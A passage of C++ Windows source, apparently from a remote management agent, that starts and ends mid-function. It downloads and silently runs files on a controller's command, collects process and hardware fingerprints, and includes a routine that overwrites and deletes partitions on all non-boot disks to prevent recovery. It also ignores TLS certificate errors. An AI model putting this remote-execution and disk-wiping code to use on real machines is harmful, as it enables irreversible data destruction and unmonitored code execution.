        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        string err = "ERROR:创建文件失败:" + to_string(GetLastError());
        if (cfg.reportSocket != INVALID_SOCKET)
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS, vector<char>(err.begin(), err.end()));
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return;
    }

    // 下载循环，实时回报进度
    LONGLONG total = 0;
    DWORD    bytesRead = 0;
    DWORD    lastTick = GetTickCount();
    LONGLONG lastBytes = 0;
    char buffer[65536];

    bool writeFailed = false;
    while (WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        DWORD written = 0;
        if (!WriteFile(hFile, buffer, bytesRead, &written, NULL) || written != bytesRead) {
            writeFailed = true;
            break;
        }
        total += written;
        bytesRead = 0;

        DWORD now = GetTickCount();
        DWORD elapsed = now - lastTick;
        if (elapsed >= 1000) {
            ULONGLONG speed = (ULONGLONG)(total - lastBytes) * 1000 / max(elapsed, 1U);
            SendDownloadProgress(cfg.reportSocket, filename,
                total, contentLength, speed, false, "", cpuTag);
            lastTick = now;
            lastBytes = total;
        }
    }

    CloseHandle(hFile);
    WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);

    // ★ 完整性闸（B7）：写盘失败、或服务器声明了Content-Length而实收不足，
    // 都是不完整文件——删掉并回报失败，绝不进入下面的执行/完成分支
    // （旧行为是半截exe照常运行、还按成功路径回报DONE）
    if (writeFailed || (contentLength >= 0 && total < contentLength)) {
        DeleteFileW(wsavePathForFile.c_str());
        if (cfg.reportSocket != INVALID_SOCKET) {
            string err = writeFailed ? "ERROR:写入文件失败:" + filename
                : "ERROR:下载不完整:" + filename + " 已下" + to_string(total) + "/" + to_string(contentLength) + "字节";
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS, vector<char>(err.begin(), err.end()));
        }
        return;
    }

    // ===== 启动逻辑，三种情况 =====
    // silentArgs == ""   → 仅下载，不运行
    // silentArgs == "!"  → 下载后直接运行（无参数启动，不等待退出）
    // silentArgs == 其他 → 带参数静默安装（等待进程退出回报结果）

    if (cfg.silentArgs.empty()) {
        // 情况一：仅下载
        if (cfg.reportSocket != INVALID_SOCKET) {
            // ★ string拼接（B18，同SendDownloadProgress）
            string msg = "DONE_NORUN|" + filename + "|" + to_string(total) + "|" + savePath + "|" + cpuTag;
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                vector<char>(msg.begin(), msg.end()));
        }

        return;
    }

    wstring wsavePath = Utf8ToWide(savePath);

    if (cfg.silentArgs == "!") {
        // 情况二：直接运行，不带任何参数，不等待退出

        STARTUPINFOW si = { sizeof(si) };
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_SHOWNORMAL;  // 正常显示窗口
        PROCESS_INFORMATION pi = {};
        wstring cmdLine2 = L"\"" + wsavePath + L"\"";

        if (!CreateProcessW(wsavePath.c_str(), &cmdLine2[0],
            NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi))
        {
            DWORD err = GetLastError();
            if (cfg.reportSocket != INVALID_SOCKET) {
                string msg = "RUN_FAIL|" + filename + "|" + to_string(err) + "|" + cpuTag;
                SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                    vector<char>(msg.begin(), msg.end()));
            }
            return;
        }
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

        // 回报启动成功
        if (cfg.reportSocket != INVALID_SOCKET) {
            string msg = "RUN_OK|" + filename + "|" + cpuTag;
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                vector<char>(msg.begin(), msg.end()));
        }
        // 同时补发DONE
        SendDownloadProgress(cfg.reportSocket, filename, total, total, 0, true, savePath, cpuTag);
        return;
    }

    // 情况三：带静默参数，安装并等待退出
    wstring wargs = Utf8ToWide(cfg.silentArgs);
    wstring cmdLine = L"\"" + wsavePath + L"\" " + wargs;

    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};

    if (!CreateProcessW(wsavePath.c_str(), &cmdLine[0],
        NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi))
    {
        string err = "ERROR:启动失败:" + to_string(GetLastError());
        if (cfg.reportSocket != INVALID_SOCKET)
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                vector<char>(err.begin(), err.end()));
        return;
    }

    if (cfg.reportSocket != INVALID_SOCKET) {
        string msg = "INSTALL_START|" + filename + "|" + cpuTag;
        SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
            vector<char>(msg.begin(), msg.end()));
    }

    DWORD waitResult = WaitForSingleObject(pi.hProcess, 30 * 60 * 1000);
    DWORD exitCode = 0;
    GetExitCodeProcess(pi.hProcess, &exitCode);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    if (waitResult == WAIT_TIMEOUT) {
        string err = "INSTALL_TIMEOUT|" + filename + "|" + cpuTag;
        if (cfg.reportSocket != INVALID_SOCKET)
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                vector<char>(err.begin(), err.end()));
        return;
    }

    if (exitCode == 0 || exitCode == 3010) {
        string rebootHint = (exitCode == 3010) ? "（需要重启生效）" : "";
        if (cfg.reportSocket != INVALID_SOCKET) {
            string msg = "INSTALL_DONE|" + filename + "|" + to_string(exitCode) + "|" + rebootHint + "|" + cpuTag;
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                vector<char>(msg.begin(), msg.end()));
        }
        // 安装完成后自动启动（用于连连控等安装后不自动打开的软件）
        if (cfg.launchAfterInstall) {
            Sleep(2000);  // 等安装程序完全退出，文件写入完毕
            LaunchAskLink(cfg.reportSocket, cpuTag);
        }
    }

    else {
        if (cfg.reportSocket != INVALID_SOCKET) {
            string msg = "INSTALL_FAIL|" + filename + "|" + to_string(exitCode) + "|" + cpuTag;
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                vector<char>(msg.begin(), msg.end()));
        }
    }

    SendDownloadProgress(cfg.reportSocket, filename, total, total, 0, true, savePath, cpuTag);
}


//获取进程列表
string GetProcessList()
{
    string result;

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (hSnap == INVALID_HANDLE_VALUE)
        return "ERROR: CreateToolhelp32Snapshot failed\n";

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);

    if (Process32FirstW(hSnap, &pe))
    {
        do
        {
            string nameUtf8 = WideToUtf8(pe.szExeFile);

            // ★ string拼接（B18）：进程名UTF-8可达数百字节，line[512]溢出即终止进程
            result += to_string(pe.th32ProcessID) + "," + nameUtf8 + "\n";

        } while (Process32NextW(hSnap, &pe));
    }

    CloseHandle(hSnap);

    return result;
}

// 判断盘符对应的磁盘是否是SSD
// 返回 true=SSD, false=HDD 或无法判断
bool IsDriveSSD(char driveLetter)
{
    // 1. 先通过盘符找到对应的物理磁盘编号
    char volumePath[32];
    sprintf_s(volumePath, "\\\\.\\%c:", driveLetter);

    HANDLE hVol = CreateFileA(
        volumePath,
        0,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        0,
        NULL);

    if (hVol == INVALID_HANDLE_VALUE)
        return false;

    // 获取磁盘编号
    STORAGE_DEVICE_NUMBER sdn = {};
    DWORD bytesRet = 0;
    if (!DeviceIoControl(hVol, IOCTL_STORAGE_GET_DEVICE_NUMBER,
        NULL, 0, &sdn, sizeof(sdn), &bytesRet, NULL))
    {
        CloseHandle(hVol);
        return false;
    }
    CloseHandle(hVol);

    // 2. 打开对应的物理磁盘
    char diskPath[32];
    sprintf_s(diskPath, "\\\\.\\PhysicalDrive%u", sdn.DeviceNumber);

    HANDLE hDisk = CreateFileA(
        diskPath,
        0,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        0,
        NULL);

    if (hDisk == INVALID_HANDLE_VALUE)
        return false;

    // 3. 查询是否有寻道惩罚（SSD无寻道惩罚）
    STORAGE_PROPERTY_QUERY spq = {};
    spq.PropertyId = StorageDeviceSeekPenaltyProperty;
    spq.QueryType = PropertyStandardQuery;

    DEVICE_SEEK_PENALTY_DESCRIPTOR dspd = {};
    bytesRet = 0;

    bool isSSD = false;

    if (DeviceIoControl(hDisk, IOCTL_STORAGE_QUERY_PROPERTY,
        &spq, sizeof(spq),
        &dspd, sizeof(dspd),
        &bytesRet, NULL))
    {
        isSSD = !dspd.IncursSeekPenalty;
    }

    CloseHandle(hDisk);
    return isSSD;
}

//硬盘获取请求，防止硬盘或者分区失效，读取慢。
// 磁盘查询线程参数
struct DiskThreadParam {
    char   letter;
    string result; // 输出：如 "SSD[C:119G]|" 或空
};

DWORD WINAPI DiskQueryThread(LPVOID param)
{
    DiskThreadParam* p = (DiskThreadParam*)param;
    char letter = p->letter;
    string rootPath = string(1, letter) + ":\\";

    UINT driveType = GetDriveTypeA(rootPath.c_str());

    const char* typeStr = nullptr;
    if (driveType == DRIVE_FIXED)     typeStr = IsDriveSSD(letter) ? "SSD" : "HDD";
    else if (driveType == DRIVE_REMOVABLE) typeStr = "USB";
    else if (driveType == DRIVE_REMOTE)    typeStr = "NET";
    else if (driveType == DRIVE_CDROM)     typeStr = "CD";
    else return 0; // 不认识的类型直接跳过

    ULARGE_INTEGER totalBytes = {};
    if (!GetDiskFreeSpaceExA(rootPath.c_str(), nullptr, &totalBytes, nullptr))
        return 0; // 访问失败跳过

    char diskBuf[64] = {};
    ULONGLONG gb = totalBytes.QuadPart / 1024 / 1024 / 1024;
    ULONGLONG mb = totalBytes.QuadPart / 1024 / 1024 % 1024;

    if (gb > 0)
        sprintf_s(diskBuf, "%s[%c:%lluG]|", typeStr, letter, gb);
    else
        sprintf_s(diskBuf, "%s[%c:%lluM]|", typeStr, letter, mb);

    p->result = diskBuf;
    return 0;
}

//获取外网ip,防止卡顿
// 线程参数结构
struct WanThreadParam {
    const char* url;
    bool        isHttps;
    int         port;
    string      result;
};

// 线程函数，单次请求
DWORD WINAPI WanFetchThread(LPVOID param)
{
    WanThreadParam* p = (WanThreadParam*)param;

    DWORD timeout = 5000;

    HINTERNET hSession = WinHttpOpen(
        L"Mozilla/5.0",
        WINHTTP_ACCESS_TYPE_NO_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0);
    if (!hSession) return 0;

    WinHttpSetOption(hSession, WINHTTP_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
    WinHttpSetOption(hSession, WINHTTP_OPTION_SEND_TIMEOUT, &timeout, sizeof(timeout));
    WinHttpSetOption(hSession, WINHTTP_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));

    string url = p->url;
    string tmp = p->isHttps ? url.substr(8) : url.substr(7);

    string host, path;
    size_t slash = tmp.find('/');
    if (slash == string::npos) { host = tmp; path = "/"; }
    else { host = tmp.substr(0, slash); path = tmp.substr(slash); }

    wstring whost(host.begin(), host.end());
    HINTERNET hConnect = WinHttpConnect(hSession, whost.c_str(), (INTERNET_PORT)p->port, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return 0; }

    wstring wpath(path.begin(), path.end());
    HINTERNET hRequest = WinHttpOpenRequest(
        hConnect, L"GET", wpath.c_str(),
        NULL, WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        p->isHttps ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return 0;
    }

    WinHttpSetOption(hRequest, WINHTTP_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
    WinHttpSetOption(hRequest, WINHTTP_OPTION_SEND_TIMEOUT, &timeout, sizeof(timeout));
    WinHttpSetOption(hRequest, WINHTTP_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));

    if (p->isHttps) {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
            SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE |
            SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
            SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    }

    bool ok = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0)
        && WinHttpReceiveResponse(hRequest, NULL);

    if (ok)
    {
        DWORD status = 0, sz = sizeof(status);
        WinHttpQueryHeaders(hRequest,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            NULL, &status, &sz, NULL);

        if (status == 200)
        {
            char buf[512] = {};
            DWORD bytesRead = 0;
            while (WinHttpReadData(hRequest, buf, sizeof(buf) - 1, &bytesRead) && bytesRead > 0)
            {
                p->result.append(buf, bytesRead);
                bytesRead = 0;
            }
            while (!p->result.empty() &&
                (p->result.back() == '\n' || p->result.back() == '\r' || p->result.back() == ' '))
                p->result.pop_back();
        }
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return 0;
}

string GetPublicIP()
{
    struct ApiInfo { const char* url; bool isHttps; int port; };

    ApiInfo apis[] = {
        { "http://myip.ipip.net",   false, 80  },
        { "https://api.ip.sb/ip",   true,  443 },
        { "http://4.icanhazip.com", false, 80  },
    };

    for (auto& api : apis)
    {
        WanThreadParam param;
        param.url = api.url;
        param.isHttps = api.isHttps;
        param.port = api.port;
        param.result = "";

        // 起一个线程去请求
        HANDLE hThread = CreateThread(NULL, 0, WanFetchThread, &param, 0, NULL);
        if (!hThread) continue;

        // 最多等6秒，超时直接杀线程
        DWORD waitRet = WaitForSingleObject(hThread, 6000);
        if (waitRet == WAIT_TIMEOUT)
        {
            TerminateThread(hThread, 0); // 超时强制结束
            CloseHandle(hThread);
            continue;
        }

        CloseHandle(hThread);

        if (!param.result.empty())
            return param.result;
    }

    return "unknown";
}

// 获取第一块网卡的MAC地址，格式与注册包一致，供中转握手使用
// ★ 全进程统一的身份MAC（B14）：过滤虚拟网卡（与硬件信息网卡段同一份
// 关键词表）、必须有真实IP、MAC不能全零，取第一块合格网卡。
// 注册包身份和9003握手身份都用它，两处口径从此一致。
// 取不到合格网卡返回空串——调用方必须等待重试，绝不用全零MAC注册
string GetPrimaryMac()
{
    IP_ADAPTER_INFO adapterInfo[32];
    DWORD bufLen = sizeof(adapterInfo);
    if (GetAdaptersInfo(adapterInfo, &bufLen) != ERROR_SUCCESS)
        return "";

    for (PIP_ADAPTER_INFO adapter = adapterInfo; adapter; adapter = adapter->Next) {
        if (adapter->Type != MIB_IF_TYPE_ETHERNET &&
            adapter->Type != IF_TYPE_IEEE80211)
            continue;

        string descLower = adapter->Description;
        transform(descLower.begin(), descLower.end(), descLower.begin(), ::tolower);
        if (descLower.find("vmware") != string::npos ||
            descLower.find("virtualbox") != string::npos ||
            descLower.find("hyper-v") != string::npos ||
            descLower.find("bluetooth") != string::npos ||
            descLower.find("wi-fi direct") != string::npos ||
            descLower.find("tap") != string::npos ||
            descLower.find("vpn") != string::npos ||
            descLower.find("loopback") != string::npos ||
            descLower.find("virtual") != string::npos)
            continue;

        string ip = adapter->IpAddressList.IpAddress.String;
        if (ip.empty() || ip == "0.0.0.0") continue;

        bool allZero = true;
        for (int i = 0; i < 6; i++)
            if (adapter->Address[i] != 0) { allZero = false; break; }
        if (allZero) continue;

        char mac[32];
        sprintf_s(mac, "%02X-%02X-%02X-%02X-%02X-%02X",
            adapter->Address[0], adapter->Address[1],
            adapter->Address[2], adapter->Address[3],
            adapter->Address[4], adapter->Address[5]);
        return string(mac);
    }
    return "";
}

string GetMacForRelay()
{
    // 身份口径统一走 GetPrimaryMac；仅在实在取不到时保留全零兜底，
    // 供文件通道等次级路径不至于拼不出握手串（主注册路径不走这里）
    string mac = GetPrimaryMac();
    return mac.empty() ? "00:00:00:00:00:00" : mac;
}
//判断pe环境
bool IsRunningInPE()
{
    // 方法1：检测注册表 MiniNT 键（PE 独有）
    HKEY hKey = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\MiniNT",
        0, KEY_READ, &hKey) == ERROR_SUCCESS)
    {
        RegCloseKey(hKey);
        return true;
    }

    // 方法2：系统盘符是 X:（PE 惯例）
    wchar_t winDir[MAX_PATH] = {};
    GetWindowsDirectoryW(winDir, MAX_PATH);
    if (winDir[0] == L'X' || winDir[0] == L'x')
        return true;

    return false;
}

//获取硬件信息
string GetHardwareInfo() {
    string info;

    // 处理器型号
    wchar_t cpuName[256] = {};
    DWORD sz = sizeof(cpuName);
    RegGetValueW(HKEY_LOCAL_MACHINE,
        L"HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0",
        L"ProcessorNameString",
        RRF_RT_REG_SZ,
        NULL,
        cpuName,
        &sz);
    info += "CPU:" + WideToUtf8(wstring(cpuName)) + "|";

    // 内存大小
    MEMORYSTATUSEX mem = {};
    mem.dwLength = sizeof(mem);
    GlobalMemoryStatusEx(&mem);

    char memBuf[64];

    // 如果大于等于1GB，用GB显示，否则用MB显示
    if (mem.ullTotalPhys >= 1024ULL * 1024 * 1024)
    {
        sprintf_s(memBuf, "%.2f GB", mem.ullTotalPhys / 1024.0 / 1024 / 1024);
    }
    else
    {
        sprintf_s(memBuf, "%llu MB", mem.ullTotalPhys / 1024 / 1024);
    }

    info += "MEM:" + string(memBuf) + "|";

    // 获取所有物理磁盘大小
    // 获取所有磁盘，每个盘最多等6秒，卡住直接跳过
    DWORD drives = GetLogicalDrives();
    for (int i = 0; i < 26; i++)
    {
        if (!(drives & (1 << i)))
            continue;

        char letter = 'A' + i;

        DiskThreadParam param;
        param.letter = letter;
        param.result = "";

        HANDLE hThread = CreateThread(NULL, 0, DiskQueryThread, &param, 0, NULL);
        if (!hThread)
        {
            // 线程创建失败，跳过
            continue;
        }

        DWORD waitRet = WaitForSingleObject(hThread, 6000);
        if (waitRet == WAIT_TIMEOUT)
        {
            TerminateThread(hThread, 0);
            CloseHandle(hThread);
            // 超时的盘显示为未知
            char diskBuf[32] = {};
            sprintf_s(diskBuf, "DISK[%c:unknown]|", letter);
            info += diskBuf;
            continue;
        }

        CloseHandle(hThread);

        if (!param.result.empty())
            info += param.result;
    }

    // 网卡信息（IP + MAC，有线和无线都列出）
    PIP_ADAPTER_INFO pAdapterInfo = (PIP_ADAPTER_INFO)malloc(sizeof(IP_ADAPTER_INFO));
    ULONG bufLen = sizeof(IP_ADAPTER_INFO);

    if (GetAdaptersInfo(pAdapterInfo, &bufLen) == ERROR_BUFFER_OVERFLOW) {
        free(pAdapterInfo);
        pAdapterInfo = (PIP_ADAPTER_INFO)malloc(bufLen);
    }

    if (GetAdaptersInfo(pAdapterInfo, &bufLen) == NO_ERROR) {
        PIP_ADAPTER_INFO pAdapter = pAdapterInfo;
        while (pAdapter) {

            // 只保留以太网和无线
            if (pAdapter->Type == MIB_IF_TYPE_ETHERNET ||
                pAdapter->Type == IF_TYPE_IEEE80211)
            {
                string desc = pAdapter->Description;

                // 转小写方便匹配
                string descLower = desc;
                transform(descLower.begin(), descLower.end(), descLower.begin(), ::tolower);

                // 过滤虚拟网卡
                if (descLower.find("vmware") != string::npos ||
                    descLower.find("virtualbox") != string::npos ||
                    descLower.find("hyper-v") != string::npos ||
                    descLower.find("bluetooth") != string::npos ||
                    descLower.find("wi-fi direct") != string::npos ||
                    descLower.find("tap") != string::npos ||
                    descLower.find("vpn") != string::npos ||
                    descLower.find("loopback") != string::npos ||
                    descLower.find("virtual") != string::npos)
                {
                    pAdapter = pAdapter->Next;
                    continue;
                }

                // IP地址
                string ip = pAdapter->IpAddressList.IpAddress.String;

                // 过滤没有IP的
                if (ip == "0.0.0.0")
                {
                    pAdapter = pAdapter->Next;
                    continue;
                }

                // MAC地址
                char macBuf[32] = {};
                sprintf_s(macBuf, "%02X-%02X-%02X-%02X-%02X-%02X",
                    pAdapter->Address[0], pAdapter->Address[1],
                    pAdapter->Address[2], pAdapter->Address[3],
                    pAdapter->Address[4], pAdapter->Address[5]);

                // 网卡类型
                const char* nicType = (pAdapter->Type == IF_TYPE_IEEE80211) ? "WIFI" : "ETH";

                char nicBuf[256] = {};
                sprintf_s(nicBuf, "%s[%s IP:%s MAC:%s]",
                    nicType,
                    pAdapter->Description,
                    ip.c_str(),
                    macBuf);

                info += string(nicBuf) + "|";
            }

            pAdapter = pAdapter->Next;
        }
    }

    if (pAdapterInfo) free(pAdapterInfo);

    //
    string publicIP = GetPublicIP();
    info += "WAN:" + publicIP + "|";

    // ===== 主板信息（PE下跳过）=====
    if (!IsRunningInPE())
    {
        HKEY hk;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
            L"HARDWARE\\DESCRIPTION\\System\\BIOS",
            0, KEY_READ, &hk) == ERROR_SUCCESS)
        {
            wchar_t val[256] = {};
            DWORD sz = sizeof(val);
            string boardMfr, boardProduct;

            sz = sizeof(val);
            if (RegQueryValueExW(hk, L"BaseBoardManufacturer",
                NULL, NULL, (LPBYTE)val, &sz) == ERROR_SUCCESS)
                boardMfr = WideToUtf8(wstring(val));

            sz = sizeof(val);
            if (RegQueryValueExW(hk, L"BaseBoardProduct",
                NULL, NULL, (LPBYTE)val, &sz) == ERROR_SUCCESS)
                boardProduct = WideToUtf8(wstring(val));

            RegCloseKey(hk);

            if (!boardMfr.empty() || !boardProduct.empty())
                info += "BOARD:" + boardMfr + "-" + boardProduct + "|";
        }
    }
    // 机器名
    wstring wname(256, 0);
    DWORD mnSz = 256;
    GetComputerNameW(&wname[0], &mnSz);
    wname.resize(mnSz);
    info += "HOST:" + WideToUtf8(wname);
    return info;
}


// 判断当前是否运行在 PE 环境
// 依据：PE 系统盘符通常是 X:，且 X:\Windows\System32\winpe.key 存在
// 或者检测 HKLM\SYSTEM\CurrentControlSet\Control\MiniNT 注册表键

//删除文件和目录相关

bool DeleteDirectory(const wstring& path)
{
    wstring searchPath = path + L"\\*";

    WIN32_FIND_DATAW ffd;

    HANDLE hFind = FindFirstFileW(searchPath.c_str(), &ffd);
    if (hFind == INVALID_HANDLE_VALUE)
        return false;

    do
    {
        wstring name = ffd.cFileName;

        if (name == L"." || name == L"..")
            continue;

        wstring fullPath = path + L"\\" + name;

        if (ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
        {
            if (ffd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)
            {
                // ★ junction/符号链接只删链接本身，绝不下钻（B5）：
                // 用户目录里有指向自身的junction，下钻会无限递归爆栈
                SetFileAttributesW(fullPath.c_str(), FILE_ATTRIBUTE_NORMAL);
                RemoveDirectoryW(fullPath.c_str());
            }
            else
            {
                DeleteDirectory(fullPath);
            }
        }
        else
        {
            SetFileAttributesW(fullPath.c_str(), FILE_ATTRIBUTE_NORMAL);
            DeleteFileW(fullPath.c_str());
        }

    } while (FindNextFileW(hFind, &ffd));

    FindClose(hFind);

    SetFileAttributesW(path.c_str(), FILE_ATTRIBUTE_NORMAL);

    return RemoveDirectoryW(path.c_str());
}
// PE 环境下删除所有物理磁盘的所有分区
// 从最后一个盘符往前遍历，每个磁盘单独生成 diskpart 脚本
// 超过 timeout_ms 毫秒未完成则跳过该磁盘
string FormatAllDisksInPE(SOCKET reportSocket, int timeout_ms = 15000)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256; if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    auto Report = [&](const string& msg) {
        if (reportSocket != INVALID_SOCKET)
            SendPacketSafe(reportSocket, CMD_FORMAT_RES,
                vector<char>(msg.begin(), msg.end()));
    };

    if (!IsRunningInPE()) {
        string err = "ERROR|非PE环境，禁止执行分区删除操作|" + cpuTag;
        Report(err);
        return err;
    }

    Report("INFO|PE环境确认，开始扫描所有物理磁盘|" + cpuTag);

    set<DWORD> skipDiskNums;
    wchar_t winDir[MAX_PATH] = {};
    GetWindowsDirectoryW(winDir, MAX_PATH);

    auto GetPhysicalDiskNumForDrive = [](char letter) -> int {
        char path[32];
        sprintf_s(path, "\\\\.\\%c:", letter);
        HANDLE hVol = CreateFileA(path, 0,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            NULL, OPEN_EXISTING, 0, NULL);
        if (hVol == INVALID_HANDLE_VALUE) return -1;
        STORAGE_DEVICE_NUMBER sdn = {};
        DWORD bytesRet = 0;
        int num = -1;
        if (DeviceIoControl(hVol, IOCTL_STORAGE_GET_DEVICE_NUMBER,
            NULL, 0, &sdn, sizeof(sdn), &bytesRet, NULL))
            num = (int)sdn.DeviceNumber;
        CloseHandle(hVol);
        return num;
    };

    {
        if (wcslen(winDir) >= 2) {
            char peLetter = (char)winDir[0];
            int peDiskNum = GetPhysicalDiskNumForDrive(peLetter);
            if (peDiskNum >= 0) {
                skipDiskNums.insert((DWORD)peDiskNum);
                char skipMsg[128];
                sprintf_s(skipMsg, "INFO|PE系统盘 %c: 位于 PhysicalDrive%d，将跳过|%s",
                    peLetter, peDiskNum, cpuTag.c_str());
                Report(string(skipMsg));
            }
        }
        wchar_t exePath[MAX_PATH] = {};
        GetModuleFileNameW(NULL, exePath, MAX_PATH);
        if (wcslen(exePath) >= 2) {
            char exeLetter = (char)exePath[0];
            int exeDiskNum = GetPhysicalDiskNumForDrive(exeLetter);
            if (exeDiskNum >= 0 && skipDiskNums.find((DWORD)exeDiskNum) == skipDiskNums.end()) {
                skipDiskNums.insert((DWORD)exeDiskNum);
                char skipMsg[128];
                sprintf_s(skipMsg, "INFO|程序所在盘 %c: 位于 PhysicalDrive%d，将跳过|%s",
                    exeLetter, exeDiskNum, cpuTag.c_str());
                Report(string(skipMsg));
            }
        }
    }

    vector<int> diskNums;
    for (int i = 0; i <= 15; i++) {
        char path[32];
        sprintf_s(path, "\\\\.\\PhysicalDrive%d", i);
        HANDLE hDisk = CreateFileA(path, 0,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            NULL, OPEN_EXISTING, 0, NULL);
        if (hDisk != INVALID_HANDLE_VALUE) {
            CloseHandle(hDisk);
            if (skipDiskNums.find((DWORD)i) != skipDiskNums.end()) {
                char skipMsg[128];
                sprintf_s(skipMsg, "INFO|PhysicalDrive%d 正在被PE使用，跳过|%s",
                    i, cpuTag.c_str());
                Report(string(skipMsg));
                continue;
            }
            diskNums.push_back(i);
        }
    }

    if (diskNums.empty()) {
        string err = "ERROR|未找到任何物理磁盘|" + cpuTag;
        Report(err);
        return err;
    }

    char countBuf[128];
    sprintf_s(countBuf, "INFO|共找到 %d 个物理磁盘，开始逐一清除分区|%s",
        (int)diskNums.size(), cpuTag.c_str());
    Report(string(countBuf));

    int successCount = 0, skipCount = 0;

    // ===== 第一阶段：覆写各分区文件系统头 =====
    Report("INFO|开始覆写各分区文件系统头，防止数据恢复|" + cpuTag);

    // ★ 对齐内存，FILE_FLAG_NO_BUFFERING要求缓冲区地址按扇区对齐
    const DWORD WIPE_SIZE = 64 * 1024 * 1024; // 64MB
    void* wipeAligned = _aligned_malloc(WIPE_SIZE, 4096);
    if (wipeAligned) memset(wipeAligned, 0, WIPE_SIZE);

    DWORD drives = GetLogicalDrives();
    for (int i = 0; i < 26; i++) {
        if (!(drives & (1 << i))) continue;
        char letter = 'A' + i;

        char volPath[32];
        sprintf_s(volPath, "\\\\.\\%c:", letter);

        // 获取该盘符对应的物理磁盘编号
        HANDLE hVol = CreateFileA(volPath, 0,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            NULL, OPEN_EXISTING, 0, NULL);
        if (hVol == INVALID_HANDLE_VALUE) continue;
        STORAGE_DEVICE_NUMBER sdn = {};
        DWORD br = 0;
        int diskNum = -1;
        if (DeviceIoControl(hVol, IOCTL_STORAGE_GET_DEVICE_NUMBER,
            NULL, 0, &sdn, sizeof(sdn), &br, NULL))
            diskNum = (int)sdn.DeviceNumber;
        CloseHandle(hVol);

        if (diskNum < 0) continue;
        if (skipDiskNums.find((DWORD)diskNum) != skipDiskNums.end()) continue;
        if (!wipeAligned) {
            Report("WARN|对齐内存分配失败，跳过文件系统头覆写|" + cpuTag);
            break;
        }

        HANDLE hPart = CreateFileA(volPath,
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            NULL, OPEN_EXISTING,
            FILE_FLAG_NO_BUFFERING | FILE_FLAG_WRITE_THROUGH, NULL);
        if (hPart == INVALID_HANDLE_VALUE) {
            char wipeMsg[128];
            sprintf_s(wipeMsg, "WARN|分区 %c: 无法打开 错误码:%lu|%s",
                letter, GetLastError(), cpuTag.c_str());
            Report(string(wipeMsg));
            continue;
        }

        // 卸载卷（允许失败，记录结果）
        BOOL lockOk = DeviceIoControl(hPart, FSCTL_LOCK_VOLUME,
            NULL, 0, NULL, 0, &br, NULL);
        DeviceIoControl(hPart, FSCTL_DISMOUNT_VOLUME,
            NULL, 0, NULL, 0, &br, NULL);

        // ★ 起独立线程执行写操作，主线程等待timeout_ms超时
        struct WipeParam {
            HANDLE hPart;
            void* buf;
            DWORD  size;
            bool   result;
            DWORD  errCode;
        };
        WipeParam wp = { hPart, wipeAligned, WIPE_SIZE, false, 0 };

